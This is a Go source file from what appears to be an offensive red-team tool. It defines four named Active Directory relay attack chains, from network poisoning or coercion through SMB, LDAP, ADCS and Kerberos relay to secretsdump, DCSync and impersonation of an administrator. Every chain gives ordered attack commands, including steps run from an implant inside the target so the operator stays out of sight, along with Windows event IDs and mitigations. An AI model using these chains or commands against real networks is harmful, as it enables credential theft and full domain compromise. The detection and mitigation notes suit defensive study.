package raccroute

// Named relay CHAINS — transcribed from rootsecdev/relay_bible (05-advanced-techniques,
// 02-coercion, 03-relay-targets, 06-defense).
//
// WHY A CHAIN AND NOT MORE MATRIX ROWS. The matrix in relay.go answers "may A relay to B,
// and if not, why not". It does not answer the question an operator actually has in front of
// a network: *which sequence gets me from here to domain admin, what does each step need,
// and what does the defender see*. Those are the chains below. Each one is the source's own
// sequence, reduced to: prerequisites, the ordered steps, the log artefacts, and the one
// control that breaks it.
//
// EVERY STEP HERE IS AN EXTERNAL TOOL. ntlmrelayx, responder, mitm6, PetitPotam, certipy,
// getST, secretsdump, hashcat — none of them ship with this repo, and pkg/command/relay.go
// explicitly disclaims coercion. This repo's own `relay capture` / `relay socks` / `relay
// krb` can take the RELAY position in several of these chains, and those steps are marked
// InRepo so the plan does not send an operator to an external tool for something the mesh
// can already do from inside the target network.
//
// THE DEFENDER COLUMN IS NOT DECORATION. A chain without its detections reads as a
// capability. Every chain below carries the event IDs the source lists and the mitigation
// that ends it, because the operator who runs one of these should know, before they start,
// which of the four or five log lines they are about to create is the one that gets noticed.

import "strings"

// RelayChainStep is one step of a chain.
type RelayChainStep struct {
	Tool string `json:"tool"`
	Cmd  string `json:"cmd"`
	Why  string `json:"why"`
	// InRepo marks a step this repo can perform itself (relay capture / relay socks /
	// relay krb), rather than with the source's external tool.
	InRepo bool `json:"in_repo"`
}

// RelayChain is one named path from a foothold to an objective.
type RelayChain struct {
	Key       string           `json:"key"`
	Name      string           `json:"name"`
	Objective string           `json:"objective"`
	Needs     []string         `json:"needs"`
	Steps     []RelayChainStep `json:"steps"`
	// Detects are the log artefacts the chain produces, with the event IDs from the
	// source's defence notes.
	Detects []string `json:"detects"`
	// Breaks is the control that ends this chain outright — the honest answer to "will this
	// even work here".
	Breaks string `json:"breaks"`
	// Loudest names the single noisiest step, so the operator knows where the risk sits
	// instead of averaging it over the whole chain.
	Loudest string `json:"loudest"`
}

var relayChains = []RelayChain{
	{
		Key: "poison-smb-socks", Name: "Poison → SMB relay → SOCKS sessions → creds",
		Objective: "Local admin on one or more hosts, then cached domain credentials.",
		Needs: []string{
			"Hosts with SMB signing NOT required — the relay target list is exactly that set.",
			"A position where name resolution can be answered (same broadcast domain for " +
				"LLMNR/NBT-NS), or an authenticated coercion instead.",
			"Someone to authenticate. This chain waits; it does not make anybody log in.",
		},
		Steps: []RelayChainStep{
			{Tool: "this repo", Cmd: "relayscan <cidr> --format targets", InRepo: true,
				Why: "Find the hosts that do not require signing, FROM INSIDE the segment. " +
					"The source builds this list by hand (nosigning.txt); a rascal already " +
					"sitting there can produce it without the operator's address appearing."},
			{Tool: "this repo", Cmd: "relay socks --listen <peer-ip> 445 --targets <file>", InRepo: true,
				Why: "Take the relay position on the rascal rather than on the operator's box. " +
					"Same role as `ntlmrelayx.py -tf nosigning.txt -smb2support -socks`, but the " +
					"authentication arrives at a host that belongs in that network."},
			{Tool: "responder (external)", Cmd: "responder -I <iface> -dwv   # SMB/HTTP off",
				Why: "Answer the name lookups so the auth comes to you. SMB and HTTP must be " +
					"OFF in Responder or it answers instead of the relay. Not in this repo."},
			{Tool: "impacket (external)", Cmd: "proxychains secretsdump.py <DOMAIN>/<user>@<target> -no-pass",
				Why: "Each relayed session becomes a SOCKS entry; the ones with AdminStatus TRUE " +
					"can be dumped with no password at all, because the session is already " +
					"authenticated. Check `socks` in the relay console for which."},
		},
		Detects: []string{
			"4624 Logon Type 3 with NTLM from a source IP that account never uses — the relay " +
				"position itself; machine accounts ($) authenticating from a non-DC IP are the " +
				"clearest form of it.",
			"Several different accounts authenticating from ONE source IP in a short window.",
			"Long-lived SMB sessions from a single source, reusing the same auth for different " +
				"actions over time — the SOCKS mode's signature.",
			"5145 detailed file-share access on the named pipes used for coercion.",
		},
		Breaks: "SMB signing REQUIRED on every host. Then the relayed authentication is " +
			"rejected at the target and the chain stops at step 2, whatever else is true.",
		Loudest: "secretsdump — it touches the remote registry / creates a service, and it is " +
			"what EDR tends to catch rather than the relay.",
	},
	{
		Key: "coerce-adcs-dcsync", Name: "Coerce → ADCS (certfnsh) → certificate auth → DCSync",
		Objective: "Domain admin by way of a domain controller's own certificate — the source's " +
			"\"golden path\".",
		Needs: []string{
			"An ADCS web enrolment endpoint reachable over HTTP (certsrv/certfnsh.asp).",
			"A template the machine account may enrol in (the source uses DomainController).",
			"A coercion that still works: PetitPotam (MS-EFSRPC), PrinterBug (MS-RPRN), " +
				"DFSCoerce (MS-DFSNM) or ShadowCoerce — each one patch- and service-dependent.",
			"HTTP relay to ADCS requires that the coerced auth is NOT SMB-signed-flagged: " +
				"WebDAV coercion exists precisely because SMB-sourced NTLM carries flags the " +
				"HTTP target enforces.",
		},
		Steps: []RelayChainStep{
			{Tool: "impacket (external)", Cmd: "ntlmrelayx.py -t http://<CA>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController",
				Why: "The relay position, pointed at web enrolment. Our own `relay capture` can " +
					"hold a listener, but the --adcs enrolment flow is not implemented here."},
			{Tool: "PetitPotam (external)", Cmd: "python3 PetitPotam.py <listener> <dc-ip>",
				Why: "Make the DC authenticate to you. Authenticated coercion (-u/-p) works where " +
					"the unauthenticated path is patched. ALL coercion is external to this repo."},
			{Tool: "certipy (external)", Cmd: "certipy auth -pfx <dc>.pfx -dc-ip <dc-ip>",
				Why: "Turn the issued certificate into a TGT, and out of that an NT hash for the " +
					"DC's machine account."},
			{Tool: "impacket (external)", Cmd: `secretsdump.py <domain>/<DC>\$@<dc-ip> -hashes :<nthash>`,
				Why: "DCSync with the machine account. This is the end of the chain: krbtgt " +
					"included, so everything after it is a consequence, not a step."},
		},
		Detects: []string{
			"4886/4887 certificate requested/issued — a DC's machine account enrolling in a " +
				"template it has never used before is the whole chain in one event.",
			"4768 TGT request where the certificate is the credential, for an account that does " +
				"not normally authenticate that way.",
			"5145 named-pipe access for the coercion (\\\\pipe\\\\efsrpc, \\\\pipe\\\\spoolss, " +
				"\\\\pipe\\\\netdfs depending on which one).",
			"4741 computer account created, if the operator added one for enrolment.",
		},
		Breaks: "EPA (channel binding) + HTTPS-only enrolment on the CA, or simply taking the " +
			"web-enrolment role off the CA. Patching the coercion alone moves the problem to the " +
			"next coercion.",
		Loudest: "the coercion — it is a single unusual RPC call to a domain controller, and it " +
			"is the one step a defender can alert on without tuning anything.",
	},
	{
		Key: "mitm6-ldap-rbcd", Name: "mitm6 → LDAP relay → RBCD → S4U",
		Objective: "Impersonate an administrator on a chosen host via resource-based constrained " +
			"delegation, without touching a DC's secrets.",
		Needs: []string{
			"IPv6 enabled and unmanaged (the default), so DHCPv6 can be answered.",
			"LDAP signing / channel binding NOT enforced — otherwise the relay is refused.",
			"The relayed account must be allowed to create a computer object " +
				"(ms-DS-MachineAccountQuota > 0) or one must already be controlled.",
		},
		Steps: []RelayChainStep{
			{Tool: "impacket (external)", Cmd: "ntlmrelayx.py -t ldap://<dc-ip> --delegate-access -smb2support -wh <wpad-host>",
				Why: "The relay, pointed at LDAP, asking for delegation rights rather than for a " +
					"shell. -wh serves WPAD so browsers hand over authentication."},
			{Tool: "mitm6 (external)", Cmd: "mitm6 -d <domain>",
				Why: "Become the IPv6 DNS server. This is a NETWORK-WIDE change for the duration " +
					"and the reason this chain is considered loud."},
			{Tool: "impacket (external)", Cmd: `getST.py -spn cifs/<victim-fqdn> <domain>/<ATTACKPC>\$ -impersonate Administrator`,
				Why: "S4U2Self+Proxy with the delegation rights just granted: a service ticket " +
					"for any user, on that one host."},
			{Tool: "impacket (external)", Cmd: "KRB5CCNAME=<ccache> psexec.py -k -no-pass <victim-fqdn>",
				Why: "Use the ticket. Kerberos only — there is no password anywhere in this step."},
		},
		Detects: []string{
			"4742 computer account MODIFIED — msDS-AllowedToActOnBehalfOfOtherIdentity being " +
				"written is RBCD being configured, and almost nothing legitimate writes it.",
			"4741 computer account created (the attacker's own ATTACKPC$).",
			"6004 / DHCPv6 anomalies: the IPv6 DNS server changing to an unexpected address.",
			"4768/4769 with S4U patterns: a TGS requested for a user who did not ask for it.",
		},
		Breaks: "LDAP signing AND channel binding enforced. Failing that, " +
			"ms-DS-MachineAccountQuota = 0 removes the attacker's own computer object, and " +
			"RFC-3484-style IPv6 hygiene removes mitm6's opening.",
		Loudest: "mitm6 — it rewrites DNS for the whole segment, so the first unrelated " +
			"complaint about name resolution is also the detection.",
	},
	{
		Key: "kerberos-cname", Name: "Kerberos relay via DNS CNAME (CVE-2026-20929)",
		Objective: "Relay KERBEROS, not NTLM — so \"we disabled NTLM\" does not end the story.",
		Needs: []string{
			"A DNS zone the operator can add a record to (ADIDNS is usually writable by any " +
				"authenticated user, which is the whole problem).",
			"A target that does NOT enforce the protection for its protocol: the gate is the " +
				"TARGET, not the source — see the Kerberos table in the relay matrix.",
			"The coercion still has to come from somewhere: this changes the relay, not the trigger.",
		},
		Steps: []RelayChainStep{
			{Tool: "krbrelayx (external)", Cmd: "krbrelayx.py -t <target> --dns-record <cname> ...",
				Why: "Hold the Kerberos relay. Our `relay krb` covers the listener side; the " +
					"DNS-record manipulation is external."},
			{Tool: "this repo", Cmd: "relay krb --listen <peer-ip> --target <target>", InRepo: true,
				Why: "The listener position, taken on a rascal inside the segment."},
			{Tool: "external", Cmd: "<coercion> <listener-name> <victim>",
				Why: "Coerce the victim to authenticate to the NAME that resolves to the listener " +
					"— the CNAME is what makes the Kerberos ticket valid for it."},
		},
		Detects: []string{
			"5136 directory service object modified — a new DNS record in ADIDNS, created by an " +
				"account that has no business adding one.",
			"4768/4769 service tickets for an SPN that resolves to an unexpected host.",
			"The coercion's own 5145 named-pipe access, as in every chain here.",
		},
		Breaks: "Per-protocol protection on the TARGET (EPA/channel binding, SMB signing, LDAP " +
			"signing) plus patching. Disabling NTLM does NOT break this one, which is the point.",
		Loudest: "the DNS record — it persists, it is visible in ADIDNS, and unlike the traffic " +
			"it does not disappear when the operator stops.",
	},
}

// RelayChains returns the named chains.
func RelayChains() []RelayChain { return relayChains }

// RelayChainByKey looks one up.
func RelayChainByKey(key string) (RelayChain, bool) {
	key = strings.ToLower(strings.TrimSpace(key))
	for _, c := range relayChains {
		if c.Key == key {
			return c, true
		}
	}
	return RelayChain{}, false
}

// RelayChainKeys is the key list, for help text and tests.
func RelayChainKeys() []string {
	out := make([]string, 0, len(relayChains))
	for _, c := range relayChains {
		out = append(out, c.Key)
	}
	return out
}
